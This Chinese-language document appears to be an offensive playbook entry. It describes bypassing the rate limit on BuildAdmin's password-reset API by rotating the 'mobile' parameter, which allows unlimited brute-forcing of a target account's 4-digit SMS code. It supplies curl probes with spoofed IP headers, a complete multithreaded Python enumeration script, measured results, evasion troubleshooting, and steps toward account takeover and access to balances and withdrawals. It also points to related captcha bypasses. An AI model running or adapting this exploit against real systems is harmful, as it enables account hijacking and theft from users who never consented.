# BuildAdmin /api/account/retrievePassword 频控按 mobile 记账的绕过与无限制枚举

## 前置条件
- 目标为 BuildAdmin / ThinkPHP 系（响应信封 `{code,msg,time,data}`，路由 `/index.php/api/...`）。
- 能直连真实源站（CF 前置域常回 530/1016）；本机存在 http_proxy 时必须绕过，否则按 Host 分流会得到代理页造成假阴性。
- 无需任何凭据：`retrievePassword` 在 `noNeedLogin` 动作表内。
- 需要一个已进入找回流程的 account（手机号），目标是猜到该 account 当前有效的 4 位短信码。

## Step1 基线：接口免登录可达
```bash
curl -sS --noproxy '*' -X POST \
  'http://<ORIGIN_IP>/index.php/api/account/retrievePassword' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'mobile=18888888888&account=<TARGET_MOBILE>&captcha=1111&password=Abcd1234xy&server=1'
```
实测回显（82B）：
```json
{"code":0,"msg":"请输入正确的短信验证码","time":1794314928,"data":null}
```
判据：是业务级校验文案（不是 403/429/「请先登录」/CF 挑战页），说明已走到验证码比对分支。

## Step2 频控维度对照（决定能不能绕）
同 mobile、1.5 秒内重复提交，并分别附加伪造客户 IP 头：
```bash
for H in 'X-Forwarded-For: 203.0.113.9' 'X-Real-IP: 203.0.113.10' 'Client-IP: 203.0.113.11'; do
  curl -sS --noproxy '*' -X POST \
    'http://<ORIGIN_IP>/index.php/api/account/retrievePassword' \
    -H "$H" \
    -d 'mobile=18888888888&account=<TARGET_MOBILE>&captcha=1112&password=Abcd1234xy&server=1'
done
```
三变体全部返回（68B）：
```json
{"code":0,"msg":"请不要重复提交","data":[]}
```
结论：去重键只有 `mobile`，不读 `X-Forwarded-For / X-Real-IP / Client-IP`，也没有全局累计计数。

> 反面：若换 IP 类信任头后能继续提交，说明频控按 IP 记账 —— 那属另一条路，应改为 IP 轮换而不是 mobile 轮换。

## Step3 枚举脚本（fixed account + rotating mobile）
```python
#!/usr/bin/env python3
# 固定 account，每个请求换一个全新 11 位 mobile，绕过按 mobile 的去重；
# 恒定参数：password/server；仅 captcha 变化。
import argparse, json, threading, queue, time
import requests

def worker(q, url, account, out, lock):
    # 强制直连，避免本地代理按 Host 分流
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    while True:
        try:
            code = q.get_nowait()
        except queue.Empty:
            return
        mobile = "13%09d" % (random_11())     # 每请求一个新号，长度 11 位
        data = {
            "mobile": mobile,
            "account": account,
            "captcha": "%04d" % code,
            "password": "Abcd1234xy",
            "server": "1",
        }
        t0 = time.time()
        try:
            r = s.post(url, data=data, timeout=10)
            rec = {"captcha": data["captcha"], "mobile": mobile,
                   "status": r.status_code, "bytes": len(r.content),
                   "msg": safe_msg(r), "dt": round(time.time()-t0, 3)}
        except Exception as e:
            rec = {"captcha": data["captcha"], "msg": "ERR", "err": repr(e)}
        with lock:
            out.write(json.dumps(rec, ensure_ascii=False) + "\n")

def safe_msg(r):
    try:
        return r.json().get("msg")
    except Exception:
        return r.text[:120]

def random_11():
    # 任意 11 位数字均可；不要复用，避免命中 255s 去重窗口
    import random
    return random.randint(0, 999999999)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)      # http://<ORIGIN_IP>/index.php/api/account/retrievePassword
    ap.add_argument("--account", required=True)  # 目标手机号
    ap.add_argument("--threads", type=int, default=14)
    ap.add_argument("--lo", type=int, default=0)
    ap.add_argument("--hi", type=int, default=10000)
    ap.add_argument("--out", default="enum_log.jsonl")
    a = ap.parse_args()

    q = queue.Queue()
    for c in range(a.lo, a.hi):
        q.put(c)

    lock = threading.Lock()
    t0 = time.time()
    with open(a.out, "w", encoding="utf-8") as out:
        ts = [threading.Thread(target=worker,
                               args=(q, a.url, a.account, out, lock),
                               daemon=True) for _ in range(a.threads)]
        [t.start() for t in ts]
        [t.join() for t in ts]
    dt = time.time() - t0
    print(json.dumps({"range": [a.lo, a.hi], "elapsed": round(dt, 1),
                      "rps": round((a.hi - a.lo) / dt, 1)}, ensure_ascii=False))

if __name__ == "__main__":
    main()
```

运行：
```bash
python3 enum_retrievepassword_mobile_rotation.py \
  --url 'http://<ORIGIN_IP>/index.php/api/account/retrievePassword' \
  --account <TARGET_MOBILE> --threads 14
```

## 实测数据（2026-11-10，单机）
- `sent=10000`，`elapsed=455.9s`，`rps=21.9`
- `msgs={"请输入正确的短信验证码": 10000}`
- `errors=[]`，无 429、无封禁、无 WAF 拦截
- 全部请求 `status=200, bytes=82`
- 4 位码空间 10^4，按此速率 8 分钟内可穷尽

## 判据汇总
| 现象 | 判定 |
|---|---|
| 基线返回「请输入正确的短信验证码」 | 免登录可达，进入业务校验分支 |
| 同 mobile 1.5s 内回「请不要重复提交」 | 存在去重，但键是 mobile |
| 加 XFF/X-Real-IP/Client-IP 仍「请不要重复提交」 | 频控与客户端可伪造头无关 |
| 换 mobile 持续返回业务校验文案，无 429 | 无 IP/全局频控，可无限速尝试 |
| 出现 429 / 连接被断 / 恒定超时 | 有 IP 或全局频控，降速或改 IP 轮换 |

## 失败/假阴性常见原因
1. 走了本地 HTTP 代理 → Host 分流返回代理页，误判「接口不存在」。必须 `--noproxy '*'` 或 `trust_env=False`。
2. 打的是 CF 前置域而不是源站 → 530/1016 或 5 秒盾，客户端拿不到业务文案。
3. 复用同一个 mobile → 第 2 次起全是「请不要重复提交」，误判为「有频控打不动」。
4. mobile 复用率过高（随机池太小）→ 命中 255s 去重窗口，表现为大量「请不要重复提交」而非 429。
5. 目标的 retrievePassword 已改为校验 account+mobile 绑定、或对 account 维度累计计数 → 轮换 mobile 无效，应先做同 account 换 mobile 的 2~3 次对照再决定是否跑全量。
6. `server=1` 头/参数缺失 → 部分构建会走不同分支（例如图形码校验），先按前端抓包原样复刻。

## 影响与后续利用
该缺陷把「找回口令」的短信码校验面变成可无限速的在线 oracle：一旦命中正确码，即可用同一接口携带新 `password` 完成口令重置，进而登录该 account（余额/提现面随之打开）。防护实质上只剩 4 位码本身的熵（10^4）。

## 同族参考
同一目标上的相关条目（不同利用点，别混用）：
- `buildadmin-clickcaptcha-single-point-bypass-auto-solve`：后台点选验证码单点即过
- `buildadmin-用户登录锁是-user-表-login_failure-列`：**登录**锁是账号级，换 IP/换镜像都不通（与本文的 retrievePassword 面不同，勿混淆）
- `buildadmin-graphic-captcha-offline-ocr`：4 位图形码离线识别
